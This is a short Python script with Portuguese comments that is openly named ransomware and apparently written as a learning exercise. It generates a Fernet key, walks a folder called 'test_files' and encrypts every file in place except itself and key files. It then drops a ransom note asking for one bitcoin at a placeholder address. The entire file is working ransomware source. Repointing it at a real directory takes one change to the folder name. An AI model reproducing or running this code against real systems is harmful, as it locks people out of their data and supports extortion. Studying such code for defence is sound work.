from cryptography.fernet import Fernet
import os

#1 gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2 carregar a chave de criptografia   
def carregar_chave():
    return open("chave.key", "rb").read()


# 3criptografar arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)   
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_criptografado  = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_criptografado)


# 4 encontrar arquivos em um diretório e criptografar
def encontrar_arquivos(diretorio):  
    lista = []
    for raiz, __, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

#mensagem de resgate
def mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados. Para descriptografá-los, envie 1 bitcoin para o endereço XXXXXX e entre em contato com YYYYYY.")
        f.write("Depois disto envie o comprovante de pagamento e aguarde a resposta com a chave de descriptografia.")


def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    mensagem_resgate()
    print("ransoware executado, arquivos criptografados!")

if __name__ == "__main__":
    main()